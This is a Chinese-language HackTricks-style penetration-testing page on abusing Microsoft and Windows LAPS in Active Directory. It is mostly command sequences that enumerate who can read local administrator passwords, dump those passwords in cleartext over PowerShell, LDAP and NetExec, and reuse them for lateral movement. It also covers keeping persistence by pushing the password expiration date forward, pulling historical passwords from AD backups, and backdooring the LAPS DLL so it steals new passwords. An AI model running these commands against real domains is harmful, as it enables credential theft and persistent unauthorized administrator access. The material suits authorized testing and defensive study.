# LAPS

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>基本信息

目前，在评估期间可能会遇到**2 种 LAPS 类型**：

- **旧版 Microsoft LAPS**：将本地管理员密码存储在 **`ms-Mcs-AdmPwd`** 中，并将过期时间存储在 **`ms-Mcs-AdmPwdExpirationTime`** 中。
- **Windows LAPS**（自 2023 年 4 月更新起内置于 Windows）：仍可模拟旧版模式，但在原生模式下使用 **`msLAPS-*`** 属性，支持**密码加密**、**密码历史记录**， 以及为域控制器**备份 DSRM 密码**。

LAPS 的设计目的是管理**本地管理员密码**，使加入域的计算机上的密码**唯一、随机生成并频繁更改**。如果你能够读取这些属性，通常就可以**以本地管理员身份横向移动**到受影响的主机。在许多环境中，值得关注的不仅是读取密码本身，还包括查明**哪些人被委派了密码属性的访问权限**。

### <span class="translation-source-anchor" id="legacy-microsoft-laps-attributes"></span>旧版 Microsoft LAPS 属性

在域的计算机对象中，旧版 Microsoft LAPS 的实现会添加两个属性：<sup>[[1]](#references)</sup>

- **`ms-Mcs-AdmPwd`**：**明文管理员密码**
- **`ms-Mcs-AdmPwdExpirationTime`**：**密码过期时间**

### <span class="translation-source-anchor" id="windows-laps-attributes"></span>Windows LAPS 属性

原生 Windows LAPS 会向计算机对象添加多个新属性：<sup>[[2]](#references)</sup>

- **`msLAPS-Password`**：未启用加密时，以 JSON 格式存储的明文密码数据
- **`msLAPS-PasswordExpirationTime`**：计划的过期时间
- **`msLAPS-EncryptedPassword`**：当前密码的加密值
- **`msLAPS-EncryptedPasswordHistory`**：加密的密码历史记录
- **`msLAPS-EncryptedDSRMPassword`** / **`msLAPS-EncryptedDSRMPasswordHistory`**：域控制器的加密 DSRM 密码数据
- **`msLAPS-CurrentPasswordVersion`**：基于 GUID 的版本跟踪，用于较新的回滚检测逻辑（Windows Server 2025 林架构）

当 **`msLAPS-Password`** 可读时，其值是一个 JSON 对象，包含帐户名称、更新时间和明文密码，例如：<sup>[[2]](#references)</sup>

```json
{"n":"Administrator","t":"1d8161b41c41cde","p":"A6a3#7%..."}
```

### <span class="translation-source-anchor" id="check-if-activated"></span>检查是否已启用

```bash
# Legacy Microsoft LAPS policy
reg query "HKLM\Software\Policies\Microsoft Services\AdmPwd" /v AdmPwdEnabled

dir "C:\Program Files\LAPS\CSE"
# Check if that folder exists and contains AdmPwd.dll

# Native Windows LAPS binaries / PowerShell module
Get-Command *Laps*
dir "$env:windir\System32\LAPS"

# Find GPOs that have "LAPS" or some other descriptive term in the name
Get-DomainGPO | ? { $_.DisplayName -like "*laps*" } | select DisplayName, Name, GPCFileSysPath | fl

# Legacy Microsoft LAPS-enabled computers (any Domain User can usually read the expiration attribute)
Get-DomainObject -SearchBase "LDAP://DC=sub,DC=domain,DC=local" |
  ? { $_."ms-mcs-admpwdexpirationtime" -ne $null } |
  select DnsHostname

# Native Windows LAPS-enabled computers
Get-DomainObject -LDAPFilter '(|(msLAPS-PasswordExpirationTime=*)(msLAPS-EncryptedPassword=*)(msLAPS-Password=*))' |
  select DnsHostname
```

## <span class="translation-source-anchor" id="laps-password-access"></span>LAPS 密码访问

你可以从 **下载原始 LAPS 策略** `\\dc\SysVol\domain\Policies\{4A8A4E8E-929F-401A-95BD-A7D40E0976C8}\Machine\Registry.pol`，然后使用 **`Parse-PolFile`** 包中的 [**GPRegistryPolicyParser**](https://github.com/PowerShell/GPRegistryPolicyParser) 包将此文件转换为人类可读的格式。

### <span class="translation-source-anchor" id="legacy-microsoft-laps-powershell-cmdlets"></span>旧版 Microsoft LAPS PowerShell cmdlet

如果已安装旧版 LAPS 模块，通常可以使用以下 cmdlet：

```bash
Get-Command *AdmPwd*

CommandType     Name                                               Version    Source
-----------     ----                                               -------    ------
Cmdlet          Find-AdmPwdExtendedRights                          5.0.0.0    AdmPwd.PS
Cmdlet          Get-AdmPwdPassword                                 5.0.0.0    AdmPwd.PS
Cmdlet          Reset-AdmPwdPassword                               5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdAuditing                                 5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdComputerSelfPermission                   5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdReadPasswordPermission                   5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdResetPasswordPermission                  5.0.0.0    AdmPwd.PS
Cmdlet          Update-AdmPwdADSchema                              5.0.0.0    AdmPwd.PS

# List who can read the LAPS password of the given OU
Find-AdmPwdExtendedRights -Identity Workstations | fl

# Read the password
Get-AdmPwdPassword -ComputerName wkstn-2 | fl
```

### <span class="translation-source-anchor" id="windows-laps-powershell-cmdlets"></span>Windows LAPS PowerShell cmdlet

原生 Windows LAPS 附带了新的 PowerShell 模块和新的 cmdlet：

```bash
Get-Command *Laps*

# Discover who has extended rights over the OU
Find-LapsADExtendedRights -Identity Workstations

# Read a password from AD
Get-LapsADPassword -Identity wkstn-2 -AsPlainText

# Include password history if encryption/history is enabled
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -IncludeHistory

# Query DSRM password from a DC object
Get-LapsADPassword -Identity dc01.contoso.local -AsPlainText

# Use alternate credentials for an authorized decryptor
$cred = Get-Credential CONTOSO\LAPSDecryptor
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -DecryptionCredential $cred
```

这里有几个需要注意的操作细节：<sup>[[3]](#references)</sup>

- **`Get-LapsADPassword`** 会自动处理 **旧版 LAPS**、**明文 Windows LAPS** 和 **加密的 Windows LAPS**。
- 如果密码已加密，而你可以**读取**但无法**解密**，即使 cmdlet 无法返回明文密码，也会返回诸如 **`Source`**、**`DecryptionStatus`** 之类的元数据， 以及 **`AuthorizedDecryptor`**。即使它无法返回明文密码，也会提供这些信息。
- 在**加密的 Windows LAPS** 中，**读取权限**和**解密权限**是**不同的控制项**。拥有 OU / 对象读取权限，并不意味着你就能解密 **`msLAPS-EncryptedPassword`**。
- 只有启用了 **Windows LAPS 加密**时，才有**密码历史记录**。
- 在域控制器上，返回的来源可能是 **`EncryptedDSRMPassword`**。

在评估期间，这一点很有用，因为 **`AuthorizedDecryptor`** 字段会指出**该 blob 是为哪个用户或组加密的**，这往往能将一次失败的密码读取转化为一个新的权限提升目标。

### PowerView / LDAP

也可以使用 **PowerView** 查明**谁有权读取密码并读取密码**：

```bash
# Legacy Microsoft LAPS: find principals with rights over the OU
Find-AdmPwdExtendedRights -Identity Workstations | fl

# Legacy Microsoft LAPS: read the password directly from LDAP
Get-DomainObject -Identity wkstn-2 -Properties ms-Mcs-AdmPwd,ms-Mcs-AdmPwdExpirationTime

# Native Windows LAPS clear-text mode
Get-DomainObject -Identity wkstn-2 -Properties msLAPS-Password,msLAPS-PasswordExpirationTime
```

如果 **`msLAPS-Password`** 可读，请解析返回的 JSON，并提取 **`p`** 获取密码，提取 **`n`** 获取受管理的本地管理员帐户名称。

```bash
# Extract both the password and the real managed account name
$laps = (Get-DomainObject -Identity wkstn-2 -Properties msLAPS-Password)."msLAPS-Password" | ConvertFrom-Json
$laps.n
$laps.p
```

在较新的部署中，**`n`** 字段很重要，因为 **Windows LAPS 自动帐户管理**可以指定**自定义帐户**，而不是内置的 **`Administrator`**；较新的 **Windows 11 24H2 / Windows Server 2025** 系统甚至可以**随机化**该帐户名称。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="linux--remote-tooling"></span>Linux / 远程工具

现代工具同时支持旧版 Microsoft LAPS 和 Windows LAPS。

```bash
# NetExec / CrackMapExec lineage: dump LAPS values over LDAP
nxc ldap 10.10.10.10 -u user -p password -M laps

# Filter to a subset of computers
nxc ldap 10.10.10.10 -u user -p password -M laps -o COMPUTER='WKSTN-*'

# Use read LAPS access to authenticate to hosts at scale
nxc smb 10.10.10.0/24 -u user-can-read-laps -p 'Passw0rd!' --laps

# If the local admin name is not Administrator
nxc smb 10.10.10.0/24 -u user-can-read-laps -p 'Passw0rd!' --laps customadmin

# Legacy Microsoft LAPS with bloodyAD
bloodyAD --host 10.10.10.10 -d contoso.local -u user -p 'Passw0rd!' \
  get search --filter '(ms-mcs-admpwdexpirationtime=*)' \
  --attr ms-mcs-admpwd,ms-mcs-admpwdexpirationtime
```

Notes:

- 近期版本的 **NetExec** 支持 **`ms-Mcs-AdmPwd`**、**`msLAPS-Password`** 和 **`msLAPS-EncryptedPassword`**。
- 在 Linux 上使用 **`pyLAPS`** 处理**旧版 Microsoft LAPS**仍然很有用，但它只针对 **`ms-Mcs-AdmPwd`**。
- 较新的跨平台工具（如 **`LAPS4LINUX`**、基于 **`dpapi-ng`** 的工具，以及近期的 **NetExec** 工作流）也可以从非 Windows 主机处理 **原生 Windows LAPS**。
- 如果环境使用 **加密的 Windows LAPS**，仅进行简单的 LDAP 读取是不够的；你还必须是**获准解密的主体**（或拥有等效的解密材料，例如脱机域 DPAPI-NG 根密钥材料）。<sup>[[5]](#references)</sup>
- 在 **Windows 11 24H2 / Windows Server 2025** 上，不要假定受管理的本地管理员账户始终是 **`Administrator`**。自动账户管理可以创建自定义账户，也可以选择随机化其名称，因此在大规模使用 **`--laps`** 前，应先通过 **`n`** / **`Account`** 查明账户名称。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="directory-synchronization-abuse"></span>滥用目录同步权限

如果你拥有域级的**目录同步**权限，而不是对每个计算机对象的直接读取权限，LAPS 仍然值得关注。

**`DS-Replication-Get-Changes`** 与 **`DS-Replication-Get-Changes-In-Filtered-Set`** 或 **`DS-Replication-Get-Changes-All`** 组合使用，可用于同步 **机密 / RODC 筛选**属性，例如旧版 **`ms-Mcs-AdmPwd`**。BloodHound 将此建模为 **`SyncLAPSPassword`**。有关复制权限的背景信息，请参阅[DCSync](dcsync.md)。

## LAPSToolkit

[LAPSToolkit](https://github.com/leoloobeek/LAPSToolkit) 提供了多个用于枚举 LAPS 的功能。<sup>[[6]](#references)</sup>\
其中一项功能是解析 **`ExtendedRights`**，以找出**所有启用了 LAPS 的计算机。** 这会显示专门被**委派读取 LAPS 密码**的**组**，这些组通常包含受保护组中的用户。\
将**账户**用于**将计算机加入**域后，该账户会获得对该主机的 `All Extended Rights`，而此权限使该**账户**能够**读取密码**。枚举结果可能会显示能够读取某台主机 LAPS 密码的用户账户。这有助于我们**锁定能够读取 LAPS 密码的特定 AD 用户**。

```bash
# Get groups that can read passwords
Find-LAPSDelegatedGroups

OrgUnit                                           Delegated Groups
-------                                           ----------------
OU=Servers,DC=DOMAIN_NAME,DC=LOCAL                DOMAIN_NAME\Domain Admins
OU=Workstations,DC=DOMAIN_NAME,DC=LOCAL           DOMAIN_NAME\LAPS Admin

# Checks the rights on each computer with LAPS enabled for any groups
# with read access and users with "All Extended Rights"
Find-AdmPwdExtendedRights
ComputerName                Identity                    Reason
------------                --------                    ------
MSQL01.DOMAIN_NAME.LOCAL    DOMAIN_NAME\Domain Admins   Delegated
MSQL01.DOMAIN_NAME.LOCAL    DOMAIN_NAME\LAPS Admins     Delegated

# Get computers with LAPS enabled, expiration time and the password (if you have access)
Get-LAPSComputers
ComputerName                Password       Expiration
------------                --------       ----------
DC01.DOMAIN_NAME.LOCAL      j&gR+A(s976Rf% 12/10/2022 13:24:41
```

## <span class="translation-source-anchor" id="dumping-laps-passwords-with-netexec--crackmapexec"></span>使用 NetExec / CrackMapExec 转储 LAPS 密码

如果你没有交互式 PowerShell，可以通过 LDAP 远程滥用此权限：

```bash
# Legacy syntax still widely seen in writeups
crackmapexec ldap 10.10.10.10 -u user -p password --kdcHost 10.10.10.10 -M laps

# Current project name / syntax
nxc ldap 10.10.10.10 -u user -p password -M laps
```

这会转储该用户有权读取的所有 LAPS 机密，让你可以使用不同的本地管理员密码进行横向移动。

## <span class="translation-source-anchor" id="using-laps-password"></span>使用 LAPS 密码

```bash
xfreerdp /v:192.168.1.1:3389 /u:Administrator
Password: 2Z@Ae)7!{9#Cq

python psexec.py Administrator@web.example.com
Password: 2Z@Ae)7!{9#Cq
```

## <span class="translation-source-anchor" id="laps-persistence"></span>LAPS 持久化

### <span class="translation-source-anchor" id="expiration-date"></span>到期日期

获得管理员权限后，可以**获取密码**，并通过**将到期日期设为未来日期**，来**阻止**计算机**更新**其**密码**。

旧版 Microsoft LAPS：

```bash
# Get expiration time
Get-DomainObject -Identity computer-21 -Properties ms-mcs-admpwdexpirationtime

# Change expiration time
## SYSTEM on the computer is needed
Set-DomainObject -Identity wkstn-2 -Set @{"ms-mcs-admpwdexpirationtime"="232609935231523081"}
```

原生 Windows LAPS 则使用 **`msLAPS-PasswordExpirationTime`**：

```bash
# Read the current expiration timestamp
Get-DomainObject -Identity wkstn-2 -Properties msLAPS-PasswordExpirationTime

# Push the expiration into the future
Set-DomainObject -Identity wkstn-2 -Set @{"msLAPS-PasswordExpirationTime"="133801632000000000"}
```

> [!WARNING]
> 即使**管理员**使用 **`Reset-AdmPwdPassword`** / **`Reset-LapsPassword`**，密码仍会轮换， 或者启用了**不允许密码过期时间超过策略要求**时，密码也会轮换。

### <span class="translation-source-anchor" id="snapshot-rollback-caveat-on-newer-windows-laps"></span>较新 Windows LAPS 中的快照回滚注意事项

旧式快照 / 映像回滚技巧对近期部署的 **Windows LAPS** **不再那么可靠**。在 **Windows 11 24H2 / Windows Server 2025** 上，如果林架构包含 **`msLAPS-CurrentPasswordVersion`**（**Windows Server 2025 林架构**）， 客户端会将本地缓存的 GUID 与 AD 中存储的值进行比较；如果回滚造成**状态不一致**，便会**立即轮换密码**。

实际上，这意味着基于快照的持久化或试图恢复旧的已知本地管理员密码，可能很快就会失效，而无法维持到下一次正常过期。<sup>[[2]](#references)</sup>

此保护仅适用于**由 AD 支持的 Windows LAPS**，而且仍取决于回滚后的计算机能否**重新向 AD 进行身份验证**。如果计算机无法再与 AD 通信，**密码历史记录**或**AD 备份访问权限**仍可能派上用场。

### <span class="translation-source-anchor" id="automatic-account-management-tamper-caveat"></span>自动帐户管理的篡改注意事项

启用**自动帐户管理**后，Windows LAPS 将负责管理本地管理员帐户的整个生命周期。试图重命名、重新配置或以其他方式篡改该帐户的意外操作，可能会因 **`STATUS_POLICY_CONTROLLED_ACCOUNT`** / **`ERROR_POLICY_CONTROLLED_ACCOUNT`** 而被拒绝， 因此，依赖于悄悄修改由 LAPS 管理的帐户来实现持久化，在较新的终端上不再那么可靠。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="recovering-historical-passwords-from-ad-backups"></span>从 AD 备份中恢复历史密码

启用**Windows LAPS 加密 + 密码历史记录**后，已装载的 AD 备份可能成为额外的机密信息来源。如果能够访问已装载的 AD 快照并使用**恢复模式**，就可以查询之前存储的密码，而无需联系在线 DC。<sup>[[3]](#references)</sup>

```bash
# Query a mounted AD snapshot on port 50000
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -Port 50000 -RecoveryMode

# Historical entries if history is enabled
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -IncludeHistory -Port 50000 -RecoveryMode
```

这主要与**窃取 AD 备份**、**滥用离线取证**或**访问灾难恢复介质**有关。

### <span class="translation-source-anchor" id="backdoor"></span>后门

旧版 Microsoft LAPS 的原始源代码可在[此处](https://github.com/GreyCorbel/admpwd)找到，因此可以在代码中植入后门（例如，在 `Get-AdmPwdPassword` 方法或 `Main/AdmPwd.PS/Main.cs` 中），以某种方式**窃取新密码或将其存储在某处**。

然后，编译新的 `AdmPwd.PS.dll` 并将其上传到计算机上的 `C:\Tools\admpwd\Main\AdmPwd.PS\bin\Debug\AdmPwd.PS.dll`（并更改修改时间）。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Microsoft LAPS 简介 – 本地管理员密码解决方案](https://4sysops.com/archives/introduction-to-microsoft-laps-local-administrator-password-solution/)
- [2] [适用于 Windows Server Active Directory 的 Windows LAPS 架构和权限扩展](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-technical-reference)
- [3] [开始使用 Windows LAPS 和 Windows Server Active Directory](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-scenarios-windows-server-active-directory)
- [4] [Windows LAPS 帐户管理模式](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-account-management-modes)
- [5] [LAPS 2.0 内部机制 - XPN 信息安全博客](https://blog.xpnsec.com/lapsv2-internals/)
- [6] [LAPSToolkit - leoloobeek](https://github.com/leoloobeek/LAPSToolkit)

{{#include ../../banners/hacktricks-training.md}}
